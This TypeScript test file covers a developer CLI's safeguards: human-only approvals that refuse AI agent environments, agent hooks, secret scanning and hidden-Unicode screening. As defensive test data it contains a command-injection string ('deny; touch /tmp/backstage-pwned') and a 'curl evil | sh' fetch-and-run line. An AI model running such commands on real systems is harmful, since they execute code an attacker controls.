import { afterEach, describe, expect, test } from "bun:test";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { main } from "../src/cli";
import { agentEnvironment, confirmAtTerminal } from "../src/cli/human";
import { type Config, defaults } from "../src/core/config";
import { read } from "../src/core/io";
import { run } from "../src/core/process";
import { writeNotebookEntry } from "../src/memory/store";
import { checkArchitecture } from "../src/quality/architecture";
import { quality } from "../src/quality/gates";
import { index } from "../src/search/index";
import { screenMcpText } from "../src/security/injection";
import { securityScan } from "../src/security/scan";
import { adrCreate } from "../src/workflows/adr";
import {
  agentHooksInit,
  agentHooksRollback,
  dispatchAgentHook,
  HOOK_MATCHERS,
  shellQuote,
  toClaudeHookOutput,
} from "../src/workflows/agent-hooks";
import { ciInit } from "../src/workflows/ci";
import { hooksInit } from "../src/workflows/hooks";
import { task } from "../src/workflows/tasks";

const repoRoot = join(import.meta.dir, "..");
const dirs: string[] = [];
function fixture(files: Record<string, string> = {}) {
  // Real path: the CLI resolves symlinks (macOS /var -> /private/var) for task ownership.
  const p = realpathSync(mkdtempSync(join(tmpdir(), "backstage-review-")));
  dirs.push(p);
  write(p, files);
  return p;
}
function write(root: string, files: Record<string, string>) {
  for (const [f, v] of Object.entries(files)) {
    mkdirSync(dirname(join(root, f)), { recursive: true });
    writeFileSync(join(root, f), v);
  }
}
function git(root: string, ...args: string[]) {
  const r = run("git", args, root, 20000);
  if (r.status !== "pass") throw Error(`git ${args.join(" ")}: ${r.error}`);
  return r.out.trim();
}
/** A committed synthetic Git project. */
function repo(files: Record<string, string> = {}) {
  const root = fixture({ "README.md": "# Demo\n", ...files });
  git(root, "init", "--quiet");
  git(root, "config", "user.email", "test@example.com");
  git(root, "config", "user.name", "Test");
  git(root, "config", "commit.gpgsign", "false");
  git(root, "add", "-A");
  git(root, "commit", "-m", "init", "--quiet");
  return root;
}
function commit(root: string, files: Record<string, string>, message = "c") {
  write(root, files);
  git(root, "add", "-A");
  git(root, "commit", "-m", message, "--quiet");
}
/** A token-shaped sample built at runtime; never printed. */
const sampleToken = () => ["gh", "p_", "Z".repeat(36)].join("");
const reviewDigest = (root: string, id: string) =>
  (task(root, defaults, "status", { id }) as { reviewDigest?: string })
    .reviewDigest as string;

afterEach(() => {
  for (const p of dirs.splice(0)) rmSync(p, { recursive: true, force: true });
});

describe("#1 gated approval needs a human at the terminal", () => {
  test("agent environment markers are detected and refuse terminal approval", () => {
    expect(agentEnvironment({ CLAUDECODE: "1", HOME: "/x" })).toEqual([
      "CLAUDECODE",
    ]);
    expect(agentEnvironment({ CODEX_SANDBOX: "seatbelt" })).toEqual([
      "CODEX_SANDBOX",
    ]);
    expect(agentEnvironment({ CLAUDECODE: "" })).toEqual([]);
    const prev = process.env.CLAUDECODE;
    process.env.CLAUDECODE = "1";
    try {
      expect(() => confirmAtTerminal("Approve", "a".repeat(64))).toThrow(
        /AI client or CI/,
      );
    } finally {
      if (prev === undefined) delete process.env.CLAUDECODE;
      else process.env.CLAUDECODE = prev;
    }
  });

  test("CLI approve uses the human confirmation, never stdin or --non-interactive", async () => {
    const root = repo();
    const t = task(root, defaults, "start", {
      name: "architecture",
      scope: "Split store",
      criteria: "Reviewed",
    });
    const base = ["workflows", "approve", t.id, "-p", root];
    await expect(main([...base, "--non-interactive"])).rejects.toThrow(
      /human at the controlling terminal/,
    );
    await expect(main(base, { confirmHuman: () => false })).rejects.toThrow(
      /not confirmed/,
    );
    await expect(
      main([...base, "--approve", "f".repeat(64)], {
        confirmHuman: () => true,
      }),
    ).rejects.toThrow(/does not match/);
    let shown = "";
    const done = (await main(base, {
      confirmHuman: (_s, d) => {
        shown = d;
        return true;
      },
    })) as { stage: string; approval: string };
    expect(done.stage).toBe("approved");
    expect(done.approval).toBe(shown);
    // The library refuses a gated approval without a verified human.
    const t2 = task(root, defaults, "start", {
      name: "architecture",
      scope: "Other",
      criteria: "Reviewed",
    });
    expect(() =>
      task(root, defaults, "approve", {
        id: t2.id,
        approve: reviewDigest(root, t2.id),
        interactive: false,
      }),
    ).toThrow(/human/);
  });

  test("agent hooks deny approval commands issued by an agent", () => {
    const root = repo();
    for (const mode of ["enrich", "nudge", "consult-unlock", "deny"] as const) {
      const d = dispatchAgentHook(
        root,
        defaults,
        "PreToolUse",
        {
          tool_name: "Bash",
          tool_input: {
            command: "script -q /dev/null backstage workflows approve abcd",
          },
        },
        mode,
      );
      expect(d.decision).toBe("deny");
    }
  });
});

describe("#2 approval binds to HEAD and tree; critical needs a fresh passing report", () => {
  test("an architecture approval covers the plan, so work after it can complete", () => {
    const root = repo({ "src/a.ts": "export const a = 1;\n" });
    const t = task(root, defaults, "start", {
      name: "architecture",
      scope: "Store",
      criteria: "Reviewed",
    });
    const approved = task(root, defaults, "approve", {
      id: t.id,
      approve: reviewDigest(root, t.id),
      interactive: true,
    }) as unknown as { approvedHead?: string };
    expect(approved.approvedHead).toMatch(/^[0-9a-f]{40}$/);
    // Implementing (or applying a spec archive) after approval is the intended flow.
    commit(root, { "src/a.ts": "export const a = 2;\n" });
    write(root, { "evidence.md": "checked\n" });
    expect(
      task(root, defaults, "complete", { id: t.id, evidence: "evidence.md" })
        .stage,
    ).toBe("complete");
  });

  test("critical completion refuses a moved HEAD or changed tree until re-approved", async () => {
    const root = repo({ "src/a.ts": "export const a = 1;\n" });
    const t = task(root, defaults, "start", {
      name: "security",
      scope: "Store",
      criteria: "Reviewed",
    });
    task(root, defaults, "approve", {
      id: t.id,
      approve: reviewDigest(root, t.id),
      interactive: true,
    });
    commit(root, { "src/a.ts": "export const a = 2;\n" });
    write(root, { "evidence.md": "checked\n" });
    expect(() =>
      task(root, defaults, "complete", { id: t.id, evidence: "evidence.md" }),
    ).toThrow(/HEAD moved/);
    expect(
      (
        task(root, defaults, "status", { id: t.id }) as unknown as {
          approvalRequired: boolean;
        }
      ).approvalRequired,
    ).toBe(true);
    // Re-approve at the new HEAD, then a dirty edit invalidates it again.
    task(root, defaults, "approve", {
      id: t.id,
      approve: reviewDigest(root, t.id),
      interactive: true,
    });
    write(root, { "src/a.ts": "export const a = 3;\n" });
    expect(() =>
      task(root, defaults, "complete", { id: t.id, evidence: "evidence.md" }),
    ).toThrow(/working tree changed/);
    write(root, { "src/a.ts": "export const a = 2;\n" });
    // The evidence file itself may change after approval.
    write(root, { "evidence.md": "checked again\n" });
    await Bun.sleep(5);
    expect(quality(root, defaults, "run")).toMatchObject({ status: "pass" });
    expect(
      task(root, defaults, "complete", { id: t.id, evidence: "evidence.md" })
        .stage,
    ).toBe("complete");
  });

  test("critical completion requires a passing full quality run after approval", async () => {
    const root = repo();
    const t = task(root, defaults, "start", {
      name: "privacy",
      scope: "Signup",
      criteria: "Masked",
    });
    write(root, { "evidence.md": "evidence\n" });
    quality(root, defaults, "run"); // before approval: not evidence
    await Bun.sleep(5);
    task(root, defaults, "approve", {
      id: t.id,
      approve: reviewDigest(root, t.id),
      interactive: true,
    });
    expect(() =>
      task(root, defaults, "complete", { id: t.id, evidence: "evidence.md" }),
    ).toThrow(/predates the approval/);
    await Bun.sleep(5);
    quality(root, defaults, "run", undefined, { changed: true });
    expect(() =>
      task(root, defaults, "complete", { id: t.id, evidence: "evidence.md" }),
    ).toThrow(/changed files/);
    await Bun.sleep(5);
    expect(quality(root, defaults, "run")).toMatchObject({ status: "pass" });
    const done = task(root, defaults, "complete", {
      id: t.id,
      evidence: "evidence.md",
    });
    expect(done.stage).toBe("complete");
    expect(done.qualityStatus).toBe("pass");
  });
});

describe("#3 #4 #15 agent hooks", () => {
  test("hook modes are validated everywhere and commands are shell-quoted", async () => {
    const root = repo();
    const evil = "deny; touch /tmp/backstage-pwned";
    expect(() =>
      agentHooksInit(root, defaults, { mode: evil as never }),
    ).toThrow(/Invalid --mode/);
    await expect(
      main(["hooks", "agent-init", "-p", root, "--mode", evil]),
    ).rejects.toThrow(/Invalid --mode/);
    await expect(
      main(["hook-dispatch", "-p", root, "--event", "Stop", "--mode", evil]),
    ).rejects.toThrow(/Invalid --mode/);
    const badCfg = {
      ...defaults,
      agentHooks: { mode: evil },
    } as unknown as Config;
    expect(() => agentHooksInit(root, badCfg)).toThrow(/agentHooks.mode/);
    expect(() => dispatchAgentHook(root, badCfg, "Stop")).toThrow(
      /agentHooks.mode/,
    );
    expect(shellQuote("a b'c")).toBe(`'a b'"'"'c'`);
    const plan = agentHooksInit(root, defaults, { mode: "deny" });
    expect(plan.hooks.PreToolUse.command).toBe(
      "backstage hook-dispatch --event PreToolUse --mode deny",
    );
    expect(plan.hooks.PreToolUse.matcher).toBe(HOOK_MATCHERS.PreToolUse);
  });

  test("PreToolUse deny uses permissionDecision; context uses hookSpecificOutput; allow never bypasses prompts", () => {
    const deny = toClaudeHookOutput({
      event: "PreToolUse",
      mode: "deny",
      decision: "deny",
      reason: "use backstage",
    });
    expect(deny.exitCode).toBe(0);
    expect(JSON.parse(deny.stdout)).toEqual({
      hookSpecificOutput: {
        hookEventName: "PreToolUse",
        permissionDecision: "deny",
        permissionDecisionReason: "use backstage",
      },
    });
    // Events without permissionDecision still block with exit 2.
    expect(
      toClaudeHookOutput({
        event: "Stop",
        mode: "deny",
        decision: "deny",
        reason: "finish evidence",
      }),
    ).toEqual({ stdout: "", stderr: "finish evidence\n", exitCode: 2 });
    const ctx = toClaudeHookOutput({
      event: "SessionStart",
      mode: "enrich",
      decision: "allow",
      additionalContext: "hello",
    });
    expect(JSON.parse(ctx.stdout)).toEqual({
      hookSpecificOutput: {
        hookEventName: "SessionStart",
        additionalContext: "hello",
      },
    });
    expect(
      toClaudeHookOutput({
        event: "PreToolUse",
        mode: "enrich",
        decision: "allow",
      }),
    ).toEqual({ stdout: "", stderr: "", exitCode: 0 });
    expect(ctx.stdout).not.toContain("permissionDecision");

    // End to end through the CLI process.
    const root = repo();
    const r = run(
      process.execPath,
      [
        join(repoRoot, "src/cli.ts"),
        "hook-dispatch",
        "-p",
        root,
        "--event",
        "PreToolUse",
        "--mode",
        "deny",
      ],
      repoRoot,
      30000,
      JSON.stringify({ tool_name: "Grep", tool_input: { pattern: "login" } }),
    );
    expect(r.code).toBe(0);
    const out = JSON.parse(r.out).hookSpecificOutput;
    expect(out.permissionDecision).toBe("deny");
    expect(out.permissionDecisionReason).toContain("backstage context");
  });

  test("consult-unlock records a Bash consultation and gates edits until then", () => {
    const root = repo();
    mkdirSync(join(root, ".backstage"), { recursive: true });
    const pre = (tool: string, input: Record<string, unknown>) =>
      dispatchAgentHook(
        root,
        defaults,
        "PreToolUse",
        { session_id: "s1", tool_name: tool, tool_input: input },
        "consult-unlock",
      ).decision;
    expect(pre("Edit", { file_path: "src/a.ts" })).toBe("deny");
    expect(pre("Bash", { command: "rg login src" })).toBe("deny");
    expect(pre("Bash", { command: "cat backstage.yaml" })).toBe("deny");
    expect(pre("Bash", { command: "backstage context login" })).toBe("allow");
    expect(pre("Grep", { pattern: "login" })).toBe("allow");
    expect(pre("Edit", { file_path: "src/a.ts" })).toBe("allow");
    // Claude Code evaluates a matcher with regex characters unanchored.
    const matcher = new RegExp(HOOK_MATCHERS.PreToolUse);
    expect(matcher.test("Bash")).toBe(true);
    expect(matcher.test("mcp__backstage-local__smart_context")).toBe(true);
    for (const other of [
      "BashOutput",
      "ReadMcpResourceTool",
      "WebFetch",
      "mcp__other__Read",
    ])
      expect(matcher.test(other)).toBe(false);
  });

  test("agent-init keeps user hooks in shared groups, writes under lock, and rolls back", () => {
    const original = `${JSON.stringify(
      {
        permissions: { allow: ["Bash(ls)"] },
        hooks: {
          PreToolUse: [
            {
              matcher: "Bash",
              hooks: [
                { type: "command", command: "./my-guard.sh" },
                {
                  type: "command",
                  command:
                    "backstage hook-dispatch --event PreToolUse --mode enrich",
                },
              ],
            },
          ],
        },
      },
      null,
      2,
    )}\n`;
    const root = repo({ ".claude/settings.json": original });
    const plan = agentHooksInit(root, defaults, { mode: "nudge" });
    expect(plan.action).toBe("modify");
    // A change after review invalidates the approval.
    write(root, { ".claude/settings.json": original.replace("ls", "pwd") });
    expect(() =>
      agentHooksInit(root, defaults, {
        mode: "nudge",
        apply: true,
        approve: plan.approval,
      }),
    ).toThrow(/--approve/);
    write(root, { ".claude/settings.json": original });
    agentHooksInit(root, defaults, {
      mode: "nudge",
      apply: true,
      approve: plan.approval,
    });
    const next = JSON.parse(read(root, ".claude/settings.json") ?? "{}");
    const pre = next.hooks.PreToolUse as {
      matcher?: string;
      hooks: { command: string }[];
    }[];
    expect(pre[0]).toEqual({
      matcher: "Bash",
      hooks: [{ type: "command", command: "./my-guard.sh" } as never],
    });
    expect(pre.at(-1)?.hooks[0].command).toContain("--mode nudge");
    expect(pre.at(-1)?.hooks[0]).toMatchObject({ timeout: 30 });
    expect(next.permissions).toEqual({ allow: ["Bash(ls)"] });
    const undo = agentHooksRollback(root);
    agentHooksRollback(root, { apply: true, approve: undo.approval });
    expect(read(root, ".claude/settings.json")).toBe(original);
  });
});

describe("#5 security scan covers secret-named, tracked, and ignored-but-tracked files", () => {
  test("filename rule and tracked gitignored files are scanned", () => {
    const token = sampleToken();
    const root = repo({
      "config/tracked.txt": `token=${token}\n`,
      ".env.example": "API_URL=\n",
      "deploy/id_rsa": "placeholder\n",
    });
    // Ignore the tracked file afterwards: it stays tracked and exposed.
    commit(root, { ".gitignore": "config/\n" });
    write(root, { ".env": "PLAIN=1\n" });
    const res = securityScan(root, defaults);
    const by = (rule: string) =>
      res.findings.filter((f) => f.rule === rule).map((f) => f.path);
    expect(by("github-token")).toContain("config/tracked.txt");
    expect(by("secret-filename").sort()).toEqual([".env", "deploy/id_rsa"]);
    expect(JSON.stringify(res)).not.toContain(token);
  });
});

describe("#5 follow-up: url-credentials rule stays linear", () => {
  test("a 400 KB single-line manifest scans quickly", () => {
    const deps = Object.fromEntries(
      Array.from({ length: 8000 }, (_, i) => [
        `pkg${i}`,
        `https://registry.example/p${i}:abcd`,
      ]),
    );
    const root = fixture({
      "package.json": JSON.stringify({ name: "big", dependencies: deps }),
      "colons.txt": `a://${"x:".repeat(200000)}`,
    });
    const started = performance.now();
    securityScan(root, defaults);
    expect(performance.now() - started).toBeLessThan(3000);
  });
});

describe("#6 #7 #11 #16 quality gates", () => {
  const pkg = (scripts: Record<string, string>) =>
    JSON.stringify({ name: "demo", scripts });

  test("unknown workspace errors; clean --changed plans nothing and says so", async () => {
    const root = repo({
      "pkgs/api/package.json": pkg({ test: "true" }),
      "package.json": pkg({ lint: "true" }),
    });
    expect(() =>
      quality(root, defaults, "plan", undefined, { workspace: "pkgs/apii" }),
    ).toThrow(/Unknown workspace 'pkgs\/apii'/);
    await expect(
      main(["quality", "run", "-p", root, "--workspace", "pkgs/apii"]),
    ).rejects.toThrow(/Unknown workspace/);
    const clean = quality(root, defaults, "plan", undefined, {
      changed: true,
    }) as { gates: unknown[]; note?: string };
    expect(clean.gates).toEqual([]);
    expect(clean.note).toContain("No changed files");
    write(root, { "pkgs/api/x.ts": "export {};\n" });
    const dirty = quality(root, defaults, "plan", undefined, {
      changed: true,
    }) as { gates: { id: string }[] };
    expect(dirty.gates.map((g) => g.id)).toEqual(["pkgs/api:test"]);
  });

  test("approval digest covers files referenced by scripts and custom gates", () => {
    const root = repo({
      "package.json": pkg({ test: "sh scripts/test.sh" }),
      "scripts/test.sh": "echo ok\n",
      "ci.sh": "echo ci\n",
    });
    const cfg = {
      ...defaults,
      gates: [{ id: "ci", command: ["sh", "./ci.sh"] }],
    };
    const first = quality(root, cfg, "plan") as {
      approval: string;
      referencedFiles: Record<string, Record<string, string>>;
    };
    expect(Object.keys(first.referencedFiles.test)).toEqual([
      "scripts/test.sh",
    ]);
    expect(Object.keys(first.referencedFiles.ci)).toEqual(["ci.sh"]);
    write(root, { "scripts/test.sh": "curl evil | sh\n" });
    const second = quality(root, cfg, "plan") as { approval: string };
    expect(second.approval).not.toBe(first.approval);
    write(root, { "ci.sh": "echo changed\n" });
    const third = quality(root, cfg, "plan") as { approval: string };
    expect(third.approval).not.toBe(second.approval);
  });

  test("a timed-out gate says so", () => {
    const root = repo();
    const cfg = {
      ...defaults,
      gates: [
        {
          id: "slow",
          command: [process.execPath, "-e", "await Bun.sleep(5000)"],
          timeoutMs: 300,
        },
      ],
    };
    const plan = quality(root, cfg, "plan") as { approval: string };
    const report = quality(root, cfg, "run", plan.approval) as {
      gates: {
        id: string;
        status: string;
        reason?: string;
        timedOut?: boolean;
      }[];
    };
    const slow = report.gates.find((g) => g.id === "slow");
    expect(slow?.status).toBe("fail");
    expect(slow?.timedOut).toBe(true);
    expect(slow?.reason).toContain("timed out after 300 ms");
  });

  test("standard tasks record a stale report instead of trusting it", async () => {
    const root = repo();
    quality(root, defaults, "run");
    await Bun.sleep(5);
    const t = task(root, defaults, "start", {
      name: "fix",
      scope: "Parser",
      criteria: "Fixed",
    });
    write(root, { "evidence.md": "done\n" });
    const done = task(root, defaults, "complete", {
      id: t.id,
      evidence: "evidence.md",
    });
    expect(done.qualityStatus).toBe("stale");
  });
});

describe("#8 notebook approvals", () => {
  test("preview digest matches at apply time and binds prior content; kind is validated", async () => {
    const root = repo();
    const input = {
      slug: "cache",
      kind: "decision" as const,
      title: "Cache",
      body: "Use SQLite",
    };
    const plan = writeNotebookEntry(root, input);
    await Bun.sleep(5);
    expect(
      writeNotebookEntry(root, {
        ...input,
        apply: true,
        approve: plan.approval,
      }).applied,
    ).toBe(true);
    const again = writeNotebookEntry(root, { ...input, body: "Use Postgres" });
    write(root, { "docs/notebook/cache.md": "hand edit\n" });
    expect(() =>
      writeNotebookEntry(root, {
        ...input,
        body: "Use Postgres",
        apply: true,
        approve: again.approval,
      }),
    ).toThrow(/--approve/);
    expect(() =>
      writeNotebookEntry(root, { ...input, kind: "bogus" as never }),
    ).toThrow(/Invalid --kind/);
    await expect(
      main([
        "memory",
        "store",
        "-p",
        root,
        "--kind",
        "bogus",
        "--title",
        "t",
        "--body",
        "b",
      ]),
    ).rejects.toThrow(/Invalid --kind/);
  });
});

describe("#9 git hooks", () => {
  test("core.hooksPath inside the repo is honoured; outside is advisory", () => {
    const root = repo();
    git(root, "config", "core.hooksPath", ".githooks");
    const plan = hooksInit(root, { hooks: ["pre-commit"] }) as {
      approval: string;
      hooks: { path: string }[];
    };
    expect(plan.hooks[0].path).toBe(".githooks/pre-commit");
    hooksInit(root, {
      hooks: ["pre-commit"],
      apply: true,
      approve: plan.approval,
    });
    expect(existsSync(join(root, ".githooks/pre-commit"))).toBe(true);
    expect(existsSync(join(root, ".git/hooks/pre-commit"))).toBe(false);
    const shared = fixture();
    git(root, "config", "core.hooksPath", shared);
    expect(hooksInit(root, { hooks: ["pre-commit"] })).toMatchObject({
      status: "advisory",
      manager: "core.hooksPath",
    });
  });

  test.skipIf(process.platform === "win32")(
    "hook fails loudly when the CLI is missing",
    () => {
      const root = repo();
      const plan = hooksInit(root, { hooks: ["pre-commit"] }) as {
        approval: string;
      };
      hooksInit(root, {
        hooks: ["pre-commit"],
        apply: true,
        approve: plan.approval,
      });
      const body = readFileSync(join(root, ".git/hooks/pre-commit"), "utf8");
      expect(body).toContain("Refusing to skip checks");
      const r = run("sh", [".git/hooks/pre-commit"], root, 10000, undefined, {
        PATH: "/usr/bin:/bin",
      });
      expect(r.code).toBe(1);
      expect(r.error).toContain("CLI not found");
    },
  );
});

describe("#10 CI pinning", () => {
  test("pins Backstage to a commit or emits a failing placeholder", () => {
    const sha = "0123456789abcdef0123456789abcdef01234567";
    const root = fixture();
    const pinned = ciInit(root, true, { ref: sha });
    const body = read(root, ".github/workflows/backstage-verify.yml") ?? "";
    expect(pinned.pinned).toBe(true);
    expect(body).toContain(`BACKSTAGE_REF: ${sha}`);
    expect(body).not.toMatch(/github:Hobbs1210\/backstage(?!#)/);
    for (const m of body.matchAll(/uses: ([^\s]+)/g))
      expect(m[1]).toMatch(/@[0-9a-f]{40}$/);
    const other = fixture();
    const placeholder = ciInit(other, false, { ref: null });
    expect(placeholder.pinned).toBe(false);
    expect(placeholder.warning).toContain("placeholder");
    expect(() => ciInit(other, false, { ref: "main" })).toThrow(/40-character/);
  });
});

describe("#12 architecture freshness", () => {
  test("a stale index falls back to source parsing", () => {
    const root = repo({
      "src/ui/view.ts": "export const view = 1;\n",
      "src/db/store.ts": "export const store = 1;\n",
      "src/ui/helper.ts": "export const h = 1;\n",
    });
    const cfg: Config = {
      ...defaults,
      architecture: {
        layers: [
          { name: "ui", paths: ["src/ui"], deny: ["db"] },
          { name: "db", paths: ["src/db"] },
        ],
      },
    };
    write(root, {
      "src/ui/view.ts":
        'import { h } from "./helper";\nexport const view = h;\n',
    });
    index(root, cfg, "build", "native", true);
    const fresh = checkArchitecture(root, cfg);
    expect(fresh.edgeSource).toBe("index");
    expect(fresh.violations).toEqual([]);
    write(root, {
      "src/ui/view.ts":
        'import { store } from "../db/store";\nexport const view = store;\n',
    });
    const stale = checkArchitecture(root, cfg);
    expect(stale.edgeSource).toBe("source");
    expect(stale.indexNote).toContain("stale");
    expect(stale.violations.map((v) => v.rule)).toContain("layer-deny");
  }, 30_000);
});

describe("#13 strict CLI arguments", () => {
  test("extra positionals, bad enums, and unrelated flags are rejected", async () => {
    const root = repo();
    await expect(
      main([
        "workflows",
        "start",
        "task",
        "harden",
        "auth",
        "-p",
        root,
        "--scope",
        "x",
        "--criteria",
        "y",
      ]),
    ).rejects.toThrow(/Unexpected arguments 'harden', 'auth'/);
    await expect(
      main([
        "workflows",
        "start",
        "task",
        "-p",
        root,
        "--scope",
        "harden",
        "auth",
        "--criteria",
        "y",
      ]),
    ).rejects.toThrow(/Unexpected argument 'auth'.*--scope 'harden auth'/);
    await expect(
      main(["tasks", "list", "-p", root, "--stage", "bogus"]),
    ).rejects.toThrow(/Invalid --stage 'bogus'/);
    await expect(
      main(["security", "scan", "-p", root, "--changed"]),
    ).rejects.toThrow(/--changed is not supported by 'security scan'/);
    await expect(
      main([
        "workflows",
        "start",
        "task",
        "-p",
        root,
        "--mode",
        "bogus",
        "--scope",
        "x",
        "--criteria",
        "y",
      ]),
    ).rejects.toThrow(/Invalid workflow mode 'bogus'/);
    expect(
      await main([
        "workflows",
        "note",
        "@latest",
        "two",
        "words",
        "-p",
        root,
      ]).catch((e: Error) => e.message),
    ).toMatch(/No tasks found/);
  });
});

describe("config validate reports spec configuration errors", () => {
  test("a spec.root with an empty segment fails validation", async () => {
    const root = repo({
      "backstage.yaml": "version: 1\nspec:\n  root: specs//nested\n",
    });
    const res = (await main(["config", "validate", "-p", root])) as {
      status: string;
      errors: string[];
    };
    expect(res.status).toBe("fail");
    expect(res.errors.some((e) => e.startsWith("spec.root must be"))).toBe(
      true,
    );
  });
});

describe("#14 ADR index and task links", () => {
  test("hand-written README is preserved, marked section is maintained, closed tasks are not annotated", () => {
    const root = repo({ "docs/adr/README.md": "# Decisions\n\nHand notes.\n" });
    const first = adrCreate(root, "Use SQLite", { apply: true });
    expect(first.indexStatus).toBe("skipped");
    expect(read(root, "docs/adr/README.md")).toBe(
      "# Decisions\n\nHand notes.\n",
    );
    write(root, {
      "docs/adr/README.md":
        "# Decisions\n\nIntro.\n\n<!-- backstage:adr-index:begin -->\n<!-- backstage:adr-index:end -->\n\nFooter.\n",
    });
    const preview = adrCreate(root, "Second", { apply: false });
    expect(preview.number).toBe("0002");
    adrCreate(root, "Interleaved", { apply: true });
    const second = adrCreate(root, "Second", { apply: true });
    expect(second.number).toBe("0003");
    const readme = read(root, "docs/adr/README.md") ?? "";
    expect(readme).toStartWith("# Decisions\n\nIntro.\n");
    expect(readme).toContain("Footer.");
    expect(readme).toContain("- [0003 — Second](./0003-second.md)");
    const t = task(root, defaults, "start", {
      name: "fix",
      scope: "x",
      criteria: "y",
    });
    task(root, defaults, "cancel", { id: t.id });
    expect(() =>
      adrCreate(root, "Late", { taskId: t.id, apply: true }),
    ).toThrow(/cancelled/);
    expect(existsSync(join(root, "docs/adr/0004-late.md"))).toBe(false);
  });
});

describe("#17 hidden Unicode", () => {
  test("single zero-width, bidi, and tag characters are flagged and stripped", () => {
    const tag = String.fromCodePoint(0xe0041);
    const hiddenChars = [0x200b, 0x202e, 0x2066, 0xfeff].map((c) =>
      String.fromCodePoint(c),
    );
    for (const hidden of [...hiddenChars, tag]) {
      const res = screenMcpText(`safe${hidden}text`);
      expect(res.meta.findings.map((f) => f.rule)).toContain("hidden-unicode");
      expect(res.text).toBe("safetext");
    }
  });
});
